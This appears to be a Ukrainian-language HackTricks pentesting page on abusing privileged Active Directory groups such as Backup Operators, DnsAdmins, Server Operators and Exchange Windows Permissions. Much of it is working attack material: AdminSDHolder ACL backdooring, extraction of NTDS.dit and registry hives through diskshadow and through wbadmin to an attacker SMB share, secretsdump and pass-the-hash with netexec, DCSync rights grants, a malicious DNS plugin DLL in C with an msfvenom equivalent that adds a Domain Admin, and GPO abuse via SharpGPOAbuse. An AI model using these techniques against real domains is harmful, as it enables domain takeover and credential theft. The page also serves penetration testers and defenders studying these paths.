# <span class="translation-source-anchor" id="privileged-groups"></span>Привілейовані групи

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="well-known-groups-with-administration-privileges"></span>Відомі групи з адміністративними привілеями

- **Administrators**
- **Domain Admins**
- **Enterprise Admins**

## Account Operators

Ця група має повноваження створювати облікові записи та групи, які не мають адміністративних привілеїв у домені. Крім того, члени цієї групи можуть входити локально на контролер домену (DC).

Щоб визначити членів цієї групи, виконують таку команду:

```bash
Get-NetGroupMember -Identity "Account Operators" -Recurse
```

Додавати нових користувачів дозволено, як і виконувати локальний вхід на контролер домену.<sup>[[1]](#references)</sup>

Умовний шлях від керування обліковими записами до доступу локального адміністратора — це **звичайна група, якій делеговано право читати пароль LAPS комп’ютера**. Перевірте фактичні права на зміну членства саме в цій групі, чи є вона захищеною та чи може новий або підконтрольний обліковий запис справді вступити до неї. Оновіть токен облікового запису, перш ніж перевіряти дозвіл на читання пароля LAPS цільового комп’ютера. Для зашифрованого Windows LAPS дозвіл на читання даних каталогу та повноваження на розшифрування пароля є окремими вимогами; саме по собі членство в групі або в Account Operators не підтверджує виконання жодної з них. Див. [обсяг повноважень Account Operators за документацією Microsoft](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups) і [делегування Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory).

## <span class="translation-source-anchor" id="adminsdholder-group"></span>Група AdminSDHolder

Список контролю доступу (ACL) групи **AdminSDHolder** має вирішальне значення, оскільки він визначає дозволи для всіх «захищених груп» в Active Directory, зокрема груп із високими привілеями. Цей механізм захищає такі групи, запобігаючи несанкціонованим змінам.

Зловмисник може скористатися цим, змінивши ACL групи **AdminSDHolder** і надавши звичайному користувачеві повні дозволи. Це фактично дасть цьому користувачеві повний контроль над усіма захищеними групами. Якщо дозволи цього користувача змінять або видалять, їх буде автоматично відновлено протягом години через особливості роботи системи.<sup>[[14]](#references)</sup>

В актуальній документації Windows Server кілька вбудованих груп операторів досі вважаються **захищеними** об’єктами (`Account Operators`, `Backup Operators`, `Print Operators`, `Server Operators`, `Domain Admins`, `Enterprise Admins`, `Key Admins`, `Enterprise Key Admins` тощо). Процес **SDProp** за замовчуванням запускається на **PDC Emulator** кожні 60 хвилин, установлює `adminCount=1` і вимикає успадкування для захищених об’єктів. Це корисно як для збереження доступу, так і для пошуку користувачів, які раніше мали привілеї та яких вилучили із захищеної групи, але їхній ACL досі не успадковує дозволи.<sup>[[12]](#references)</sup>

Команди для перегляду учасників і зміни дозволів:

```bash
Get-NetGroupMember -Identity "AdminSDHolder" -Recurse
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=testlab,DC=local' -PrincipalIdentity matt -Rights All
Get-ObjectAcl -SamAccountName "Domain Admins" -ResolveGUIDs | ?{$_.IdentityReference -match 'spotless'}
```

```powershell
# Hunt users/groups that still have adminCount=1
Get-ADObject -LDAPFilter '(adminCount=1)' -Properties adminCount,distinguishedName |
  Select-Object distinguishedName
```

Для прискорення процесу відновлення доступний скрипт: [Invoke-ADSDPropagation.ps1](https://github.com/edemilliere/ADSI/blob/master/Invoke-ADSDPropagation.ps1).

Докладніше див. на [ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ad-recycle-bin"></span>Кошик AD

Видимість видалених об’єктів визначається чинними дозволами каталогу; сама лише назва групи не доводить, що поточний обліковий запис може переглядати список об’єктів або відновити об’єкт. Для повного відновлення кошик AD мав бути ввімкнений до видалення, а для відновлення також потрібні право Reanimate-Tombstones на корені контексту іменування, права на перейменування та право CREATE_CHILD у контейнері призначення. [Рекомендації Microsoft щодо кошика](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) і [правила авторизації відновлення видалених об’єктів](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004) розрізняють ці умови. Обліковий запис, якому надано доступ на читання видалених об’єктів, може переглядати записи, що потенційно містять конфіденційну інформацію:

```bash
Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *
```

Це корисно для **відновлення попередніх шляхів отримання привілеїв**. Видалені об’єкти все ще можуть розкривати `lastKnownParent`, `memberOf`, `sIDHistory`, `adminCount`, старі SPN або DN видаленої привілейованої групи, яку згодом може відновити інший оператор.

Атрибути, визначені застосунком, також можуть зберігати старі облікові дані, поки об’єкт перебуває у стані видалення. Розглядайте це як окремий напрям перевірки: поточна ідентичність повинна мати дозвіл на перелік видаленого об’єкта **і** читання цього атрибута, значення має бути придатними для використання обліковими даними, а все ще активний суб’єкт має їх приймати. Самі лише членство в групі або ім’я видаленого облікового запису не доводять виконання жодної з цих умов; не виводьте значення облікових даних під час звичайного переліку об’єктів. [Документація Microsoft щодо Recycle Bin](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) описує збереження атрибутів після видалення.

```powershell
Get-ADObject -Filter 'isDeleted -eq $true' -IncludeDeletedObjects `
  -Properties samAccountName,lastKnownParent,memberOf,sIDHistory,adminCount,servicePrincipalName |
  Select-Object samAccountName,lastKnownParent,adminCount,sIDHistory,servicePrincipalName
```

### <span class="translation-source-anchor" id="reanimating-a-deleted-account-through-delegated-acls"></span>Відновлення видаленого облікового запису через делеговані ACL

Результат `WRITE` від інструмента аналізу ACL для видаленого облікового запису — це зачіпка, а не доказ того, що всі дозволи на відновлення видаленого об’єкта діють.<sup>[[18]](#references)</sup> Перевірте безпосередньо ACL видаленого об’єкта та `lastKnownParent`; шляхи BloodHound можуть не враховувати ACL видалених об’єктів.<sup>[[19]](#references)</sup> Відновлений обліковий запис може зберегти свій хеш пароля, але його відновлення не розкриває пароль і не надає права скидати пароль. Для автентифікації все одно потрібні дійсні облікові дані.<sup>[[19]](#references)</sup>

Щоб виявити приховані видалені облікові записи та підтвердити право на їх відновлення з Linux, скористайтеся `bloodyAD` з елементами керування LDAP для перероблених об’єктів і деактивованих посилань. Потім відновіть вибраний обліковий запис за його `sAMAccountName`. Замініть прикладові домен, хост та ідентифікатор на відповідні значення досліджуваного середовища; перед внесенням змін перевірте DN цільового об’єкта та `lastKnownParent`.<sup>[[19]](#references)</sup>

```bash
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get writable
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get object 'DC=example,DC=local' --attr nTSecurityDescriptor --resolve-sd | grep -i Reanimate-Tombstones
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get search -c 1.2.840.113556.1.4.2064 -c 1.2.840.113556.1.4.2065 --base 'CN=Deleted Objects,DC=example,DC=local' --filter '(sAMAccountName=*)' --attr sAMAccountName,lastKnownParent,objectSid
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' set restore target.user
```

### <span class="translation-source-anchor" id="domain-controller-access"></span>Доступ до контролера домену

Доступ до файлів на контролері домену (DC) обмежено, якщо користувач не входить до групи `Server Operators`, членство в якій змінює рівень доступу.

### <span class="translation-source-anchor" id="privilege-escalation"></span>Підвищення привілеїв

За допомогою `PsService` або `sc` із пакета Sysinternals можна переглядати й змінювати дозволи служб. Наприклад, група `Server Operators` має повний контроль над певними службами, що дає змогу виконувати довільні команди та підвищувати привілеї:<sup>[[1]](#references)</sup>

```cmd
C:\> .\PsService.exe security AppReadiness
```

Ця команда показує, що `Server Operators` мають повний доступ, який дає змогу керувати службами для підвищення привілеїв.

## <span class="translation-source-anchor" id="backup-operators"></span>Оператори резервного копіювання

Членство в `Backup Operators` може надати `SeBackupPrivilege` і `SeRestorePrivilege` на хості залежно від його локальної політики та сеансу входу. Перевірте **фактичний токен процесу, який виконує команди**, за допомогою `whoami /groups` і `whoami /priv`: саме по собі членство не доводить, що `SeBackupPrivilege` наявний і ввімкнений. Якщо привілей наявний, але вимкнений, його можна ввімкнути в цьому токені; якщо його немає або його видалено, ці операції резервного копіювання не зможуть ним скористатися. `SeBackupPrivilege` дає змогу виконувати захищені операції **читання** через API з підтримкою резервного копіювання (наприклад, `FILE_FLAG_BACKUP_SEMANTICS` або `robocopy /B`); `SeRestorePrivilege` — окремий привілей для операцій відновлення й запису. Звичайний перегляд вмісту каталогів і копіювання не обов’язково використовують механізми резервного копіювання.<sup>[[1]](#references)</sup>

Щоб отримати список членів групи, виконайте:

```bash
Get-NetGroupMember -Identity "Backup Operators" -Recurse
```

### <span class="translation-source-anchor" id="local-attack"></span>Локальна атака

На хості, де ефективний токен має привілей `SeBackupPrivilege`, наведена нижче операція копіювання з підтримкою резервного копіювання може прочитати захищений файл:

1. Імпортуйте необхідні бібліотеки:

```bash
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
```

2. Якщо привілей присутній, але вимкнений, увімкніть його та перевірте його стан у цьому процесі:

```bash
Set-SeBackupPrivilege
Get-SeBackupPrivilege
```

3. Скопіюйте файл із каталогу з обмеженим доступом, наприклад:

```bash
dir C:\Users\Administrator\
Copy-FileSeBackupPrivilege C:\Users\Administrator\report.pdf c:\temp\x.pdf -Overwrite
```

### <span class="translation-source-anchor" id="ad-attack"></span>Атака на AD

`NTDS.dit` — це база даних Active Directory на **контролері домену (DC)**. Для цього способу потрібні відповідний токен на DC і доступ до тому, на якому розміщено базу даних; членство в групі Backup Operators в іншому місці не надає доступу до конкретного DC. Робоча база даних зазвичай заблокована, тому перед її копіюванням скористайтеся доступною тіньовою копією або іншим засобом резервного копіювання. Створення тіньової копії або надання доступу до неї також залежить від конфігурації VSS на хості та прав користувача, який виконує дію. У наведеному нижче прикладі припускається, що DC зберігає `NTDS.dit` на `C:` у каталозі `\Windows\NTDS`; якщо це не так, змініть том і шлях.

#### <span class="translation-source-anchor" id="using-diskshadowexe"></span>Використання diskshadow.exe

1. Якщо це дозволено, створіть тіньову копію диска `C:` контролера домену та надайте доступ до неї як до `F:`:

```cmd
diskshadow.exe
set verbose on
set metadata C:\Windows\Temp\meta.cab
set context clientaccessible
begin backup
add volume C: alias cdrive
create
expose %cdrive% F:
end backup
exit
```

2. Скопіюйте `NTDS.dit` із тіньової копії:

```cmd
mkdir C:\Tools
Copy-FileSeBackupPrivilege F:\Windows\NTDS\ntds.dit C:\Tools\ntds.dit
```

Або скористайтеся `robocopy` для копіювання файлів:

```cmd
robocopy /B F:\Windows\NTDS C:\Tools ntds.dit
```

3. Збережіть кущ реєстру `SYSTEM` контролера домену для офлайнового витягування даних. `SAM` — це локальна база даних облікових записів на системах-членах домену; кущ реєстру `SAM` контролера домену не замінює `NTDS.dit` і не є джерелом хешу облікового запису адміністратора домену:

```cmd
reg save HKLM\SYSTEM C:\Tools\SYSTEM.SAV
```

4. Перенесіть `ntds.dit` і `SYSTEM.SAV` на хост для аналізу та витягніть хеші облікових записів домену. Натомість збережений кущ реєстру `SAM` із системи — члена домену разом із відповідним кущем `SYSTEM` дає змогу отримати хеші локальних облікових записів:

```shell-session
secretsdump.py -ntds ntds.dit -system SYSTEM.SAV LOCAL
```

5. Якщо з `NTDS.dit` було отримано хеш **доменного** адміністратора, його можна перевірити для автентифікації в домені. Хеш локального адміністратора з `SAM.SAV` — це інші облікові дані, які не дають змоги автентифікуватися як доменний адміністратор.<sup>[[11]](#references)</sup>

```bash
# Use the recovered domain Administrator NT hash to authenticate without the cleartext password
netexec winrm <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> -x "whoami"

# Or execute via SMB using an exec method
netexec smb <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> --exec-method smbexec -x cmd
```

#### <span class="translation-source-anchor" id="using-wbadminexe"></span>Використання wbadmin.exe

1. Налаштуйте файлову систему NTFS для SMB-сервера на машині атакувальника та кешуйте облікові дані SMB на цільовій машині.
2. Використайте `wbadmin.exe` для резервного копіювання системи та вилучення `NTDS.dit`:
   ```cmd
   net use X: \\<AttackIP>\sharename /user:smbuser password
   echo "Y" | wbadmin start backup -backuptarget:\\<AttackIP>\sharename -include:c:\windows\ntds
   wbadmin get versions
   echo "Y" | wbadmin start recovery -version:<date-time> -itemtype:file -items:c:\windows\ntds\ntds.dit -recoverytarget:C:\ -notrestoreacl
   ```

Для практичної демонстрації перегляньте [ДЕМОНСТРАЦІЙНЕ ВІДЕО З IPPSEC](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610s).

## DnsAdmins

Учасники групи **DnsAdmins** можуть скористатися своїми привілеями, щоб завантажити довільну DLL із привілеями SYSTEM на DNS-сервері, який часто розміщений на контролері домену. Це відкриває значні можливості для експлуатації.

Щоб отримати список учасників групи DnsAdmins, скористайтеся:

```bash
Get-NetGroupMember -Identity "DnsAdmins" -Recurse
```

### <span class="translation-source-anchor" id="execute-arbitrary-dll-cve202140469"></span>Виконання довільної DLL (CVE‑2021‑40469)

> [!NOTE]
> Ця вразливість дає змогу виконувати довільний код із привілеями SYSTEM у службі DNS (зазвичай на контролерах домену). Цю проблему виправили у 2021 році.

Учасники групи можуть змусити DNS-сервер завантажити довільну DLL (локально або з віддаленої спільної папки) за допомогою таких команд:

```bash
dnscmd [dc.computername] /config /serverlevelplugindll c:\path\to\DNSAdmin-DLL.dll
dnscmd [dc.computername] /config /serverlevelplugindll \\1.2.3.4\share\DNSAdmin-DLL.dll
An attacker could modify the DLL to add a user to the Domain Admins group or execute other commands with SYSTEM privileges. Example DLL modification and msfvenom usage:

# If dnscmd is not installed run from aprivileged PowerShell session:
Install-WindowsFeature -Name RSAT-DNS-Server -IncludeManagementTools
```

```c
// Modify DLL to add user
DWORD WINAPI DnsPluginInitialize(PVOID pDnsAllocateFunction, PVOID pDnsFreeFunction)
{
    system("C:\\Windows\\System32\\net.exe user Hacker T0T4llyrAndOm... /add /domain");
    system("C:\\Windows\\System32\\net.exe group \"Domain Admins\" Hacker /add /domain");
}
```

```bash
// Generate DLL with msfvenom
msfvenom -p windows/x64/exec cmd='net group "domain admins" <username> /add /domain' -f dll -o adduser.dll
```

Щоб DLL завантажилася, необхідно перезапустити службу DNS (для цього можуть знадобитися додаткові права):

```csharp
sc.exe \\dc01 stop dns
sc.exe \\dc01 start dns
```

Докладніше про цей вектор атаки читайте на ired.team.

#### Mimilib.dll

Для виконання команд також можна використати mimilib.dll, змінивши її так, щоб вона виконувала певні команди або запускала зворотні оболонки. [Докладніше читайте в цій публікації](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html).<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="wpad-record-for-mitm"></span>Запис WPAD для атаки «людина посередині» (MitM)

Учасники групи DnsAdmins можуть змінювати записи DNS для проведення атак «людина посередині» (MitM), створивши запис WPAD після вимкнення глобального списку блокування запитів. Для підміни та перехоплення мережевого трафіку можна використовувати інструменти Responder або Inveigh.

### Event Log Readers
Учасники цієї групи мають доступ до журналів подій, у яких можуть знайти конфіденційну інформацію, зокрема паролі у відкритому вигляді або відомості про виконання команд:

```bash
# Get members and search logs for sensitive information
Get-NetGroupMember -Identity "Event Log Readers" -Recurse
Get-WinEvent -LogName security | where { $_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'}
```

## Exchange Windows Permissions

Ця група може змінювати DACL об’єкта домену, що потенційно дає права на DCSync. Методи підвищення привілеїв із використанням цієї групи докладно описано в репозиторії Exchange-AD-Privesc на GitHub.

```bash
# List members
Get-NetGroupMember -Identity "Exchange Windows Permissions" -Recurse
```

Якщо ви можете діяти від імені члена цієї групи, класичний спосіб зловживання — надати контрольованому зловмисником обліковому запису права на реплікацію, необхідні для [DCSync](dcsync.md):

```bash
Add-DomainObjectAcl -TargetIdentity "DC=testlab,DC=local" -PrincipalIdentity attacker -Rights DCSync
Get-ObjectAcl -DistinguishedName "DC=testlab,DC=local" -ResolveGUIDs | ?{$_.IdentityReference -match 'attacker'}
```

Історично **PrivExchange** поєднував доступ до поштової скриньки, примусову автентифікацію Exchange та ретрансляцію LDAP, щоб отримати доступ до цього самого механізму. Навіть там, де цей шлях ретрансляції заблоковано, безпосереднє членство в `Exchange Windows Permissions` або контроль над сервером Exchange залишається цінним способом отримати права на реплікацію домену.

## <span class="translation-source-anchor" id="hyper-v-administrators"></span>Адміністратори Hyper-V

Адміністратори Hyper-V мають повний доступ до Hyper-V, який можна використати для отримання контролю над віртуалізованими контролерами домену. Зокрема, вони можуть клонувати працюючі контролери домену та витягувати NTLM-хеші з файлу NTDS.dit.

### <span class="translation-source-anchor" id="exploitation-example"></span>Приклад експлуатації

На практиці зловживання зазвичай передбачає **офлайновий доступ до дисків і контрольних точок контролера домену**, а не застарілі методи локального підвищення привілеїв на хості. Маючи доступ до хоста Hyper-V, оператор може створити контрольну точку або експортувати віртуалізований контролер домену, змонтувати VHDX і витягти `NTDS.dit`, `SYSTEM` та інші секрети, не взаємодіючи з LSASS усередині гостьової системи:

```bash
# Host-side enumeration
Get-VM
Get-VHD -VMId <vm-guid>

# After exporting or checkpointing the DC, mount the disk read-only
Mount-VHD -Path 'C:\HyperV\Virtual Hard Disks\DC01.vhdx' -ReadOnly
```

Звідти повторно використайте робочий процес для `Backup Operators`, щоб скопіювати `Windows\NTDS\ntds.dit` і кущі реєстру в автономному режимі. Пов’язаний робочий процес із файлами резервних копій:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

## Group Policy Creators Owners	

Ця група дозволяє учасникам створювати групові політики в домені. Однак її учасники не можуть застосовувати групові політики до користувачів або груп чи редагувати наявні GPO.

Важливий нюанс полягає в тому, що **творець стає власником нового GPO** і зазвичай отримує достатньо прав, щоб згодом його редагувати. Це робить цю групу цікавою, якщо ви можете:

- створити шкідливий GPO і переконати адміністратора прив’язати його до цільового OU або домену
- редагувати створений вами GPO, який уже прив’язано там, де це корисно
- скористатися іншим делегованим правом, яке дозволяє прив’язувати GPO, тоді як ця група дає вам можливість їх редагувати

На практиці зловживання зазвичай полягає в додаванні **Immediate Task**, **скрипту запуску**, зміні **членства в групі локальних адміністраторів** або **призначення прав користувачів** через файли політик у SYSVOL.<sup>[[3]](#references)[[4]](#references)[[13]](#references)[[16]](#references)</sup>

```bash
# Example with SharpGPOAbuse: add an immediate task that executes as SYSTEM
SharpGPOAbuse.exe --AddImmediateTask --TaskName "HT-Task" --Author TESTLAB\\Administrator --Command "cmd.exe" --Arguments "/c whoami > C:\\Windows\\Temp\\gpo.txt" --GPOName "Security Update"
```

Якщо редагувати GPO вручну через `SYSVOL`, пам’ятайте, що самої цієї зміни недостатньо: потрібно також оновити `versionNumber`, `GPT.ini`, а іноді й `gPCMachineExtensionNames`, інакше клієнти проігнорують оновлення політики.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="organization-management"></span>Керування організацією

У середовищах, де розгорнуто **Microsoft Exchange**, спеціальна група **Organization Management** має значні повноваження. Ця група має привілей **доступу до поштових скриньок усіх користувачів домену** та зберігає **повний контроль над організаційним підрозділом (OU) «Microsoft Exchange Security Groups»**. Цей контроль поширюється на групу **`Exchange Windows Permissions`**, яку можна використати для підвищення привілеїв.

### <span class="translation-source-anchor" id="privilege-exploitation-and-commands"></span>Використання привілеїв і команди

#### Print Operators

Учасники групи **Print Operators** мають кілька привілеїв, зокрема **`SeLoadDriverPrivilege`**, що дає їм змогу **локально входити на контролер домену**, вимикати його та керувати принтерами. Щоб скористатися цими привілеями, особливо якщо **`SeLoadDriverPrivilege`** не відображається в контексті без підвищених прав, необхідно обійти контроль облікових записів користувачів (UAC).<sup>[[1]](#references)</sup>

Щоб переглянути учасників цієї групи, використовують таку команду PowerShell:

```bash
Get-NetGroupMember -Identity "Print Operators" -Recurse
```

На контролерах домену ця група небезпечна, оскільки політика контролерів домену за замовчуванням надає **`SeLoadDriverPrivilege`** групі `Print Operators`. Якщо ви отримаєте токен із підвищеними привілеями для члена цієї групи, то зможете ввімкнути цей привілей і завантажити підписаний, але вразливий драйвер, щоб отримати доступ на рівні ядра/SYSTEM.<sup>[[2]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)[[17]](#references)</sup> Докладніше про роботу з токенами дивіться в розділі [Токени доступу](../windows-local-privilege-escalation/access-tokens.md).

#### Remote Desktop Users

Членам цієї групи надається доступ до ПК через протокол віддаленого робочого стола (RDP). Щоб перелічити цих членів, можна скористатися командами PowerShell:

```bash
Get-NetGroupMember -Identity "Remote Desktop Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Desktop Users"
```

Додаткові відомості про експлуатацію RDP можна знайти в спеціалізованих ресурсах із пентестингу.

#### <span class="translation-source-anchor" id="remote-management-users"></span>Користувачі віддаленого керування

Учасники можуть отримувати доступ до ПК через **Windows Remote Management (WinRM)**. Перелік цих учасників можна отримати за допомогою:

```bash
Get-NetGroupMember -Identity "Remote Management Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Management Users"
```

Для ознайомлення з техніками експлуатації, пов’язаними з **WinRM**, слід звернутися до спеціалізованої документації.

#### <span class="translation-source-anchor" id="server-operators"></span>Оператори сервера

Ця група має дозволи на виконання різних налаштувань контролерів домену, зокрема привілеї резервного копіювання та відновлення, зміну системного часу й вимкнення системи.<sup>[[1]](#references)</sup> Щоб отримати список її учасників, використовуйте наведену команду:

```bash
Get-NetGroupMember -Identity "Server Operators" -Recurse
```

На контролерах домену учасники групи `Server Operators` зазвичай успадковують достатньо прав, щоб **змінювати конфігурацію служб або запускати й зупиняти їх**, а також отримують `SeBackupPrivilege`/`SeRestorePrivilege` через політику контролерів домену за замовчуванням. На практиці це робить їх сполучною ланкою між **зловживанням керуванням службами** та **вилученням NTDS**:

```cmd
sc.exe \\dc01 query
sc.exe \\dc01 qc <service>
.\PsService.exe security <service>
```

Неможливість отримати список служб не виключає доступу до **відомої служби**. Service Control Manager перевіряє право `SC_MANAGER_ENUMERATE_SERVICE` для отримання списку окремо від `SC_MANAGER_CONNECT`; під час відкриття служби за іменем перевіряються її власні права, зокрема `SERVICE_CHANGE_CONFIG` і `SERVICE_START`. Перевірте чинний токен і ACL цієї служби, навіть якщо загальний запит `sc.exe query` завершується помилкою. Самих прав на зміну конфігурації недостатньо: можливість переходу до вищих привілеїв також залежить від облікового запису, від імені якого працює служба, прав на її запуск і зупинення та наявності придатного тригера. Див. [довідку Microsoft щодо прав доступу до служб](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

Якщо ACL служби надає цій групі права на зміну конфігурації та запуск, налаштуйте службу на виконання довільної команди, запустіть її від імені `LocalSystem`, а потім відновіть початкове значення `binPath`. Якщо керування службою обмежене, скористайтеся описаними вище методами для `Backup Operators`, щоб скопіювати `NTDS.dit`.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [ired.team – Привілейовані облікові записи та привілеї токенів](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [2] [Tarlogic – Зловживання SeLoadDriverPrivilege для підвищення привілеїв](https://www.tarlogic.com/en/blog/abusing-seloaddriverprivilege-for-privilege-escalation/)
- [3] [harmj0y – Зловживання дозволами GPO](https://blog.harmj0y.net/redteaming/abusing-gpo-permissions/)
- [4] [rastamouse – Зловживання GPO, частина 1 (Internet Archive)](https://web.archive.org/web/20190416075109/https://rastamouse.me/2019/01/gpo-abuse-part-1/)
- [5] [killswitch-GUI – HotLoad-Driver (ntloaddriver.cpp)](https://github.com/killswitch-GUI/HotLoad-Driver/blob/master/NtLoadDriver/EXE/NtLoadDriver-C%2B%2B/ntloaddriver.cpp#L13)
- [6] [tandasat – ExploitCapcom](https://github.com/tandasat/ExploitCapcom)
- [7] [TarlogicSecurity – EoPLoadDriver (eoploaddriver.cpp)](https://github.com/TarlogicSecurity/EoPLoadDriver/blob/master/eoploaddriver.cpp)
- [8] [FuzzySecurity – Capcom-Rootkit (Capcom.sys)](https://github.com/FuzzySecurity/Capcom-Rootkit/blob/master/Driver/Capcom.sys)
- [9] [SpecterOps – Посібник для фахівців із Red Team щодо GPO та OU](https://posts.specterops.io/a-red-teamers-guide-to-gpos-and-ous-f0d03976a31e)
- [10] [Microsoft Learn – Функція ZwLoadDriver](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwloaddriver)
- [11] [HTB: Baby — Анонімний LDAP → Підбір паролів → SeBackupPrivilege → Адміністратор домену](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)
- [12] [Microsoft Learn – Додаток C: Захищені облікові записи та групи в Active Directory](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/appendix-c--protected-accounts-and-groups-in-active-directory)
- [13] [WithSecure Labs – SharpGPOAbuse](https://labs.withsecure.com/tools/sharpgpoabuse)
- [14] [ired.team – Як зловживати AdminSDHolder і створювати в ньому бекдор для збереження доступу адміністратора домену](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence)
- [15] [Lab of a Penetration Tester – Зловживання привілеєм DnsAdmins для підвищення привілеїв в Active Directory](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html)
- [16] [BloodHound – Інформація про зловживання зв’язком GenericAll](https://bloodhound.specterops.io/resources/edges/generic-all)
- [17] [Undocumented NT Internals – Функція NtLoadDriver (Internet Archive)](https://web.archive.org/web/20200313000124/http://undocumented.ntinternals.net/index.html?page=UserMode%2FUndocumented%20Functions%2FExecutable%20Images%2FNtLoadDriver.html)
- [18] [MS-ADTS - Правила авторизації для відновлення видалених об’єктів](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004)
- [19] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)

{{#include ../../banners/hacktricks-training.md}}
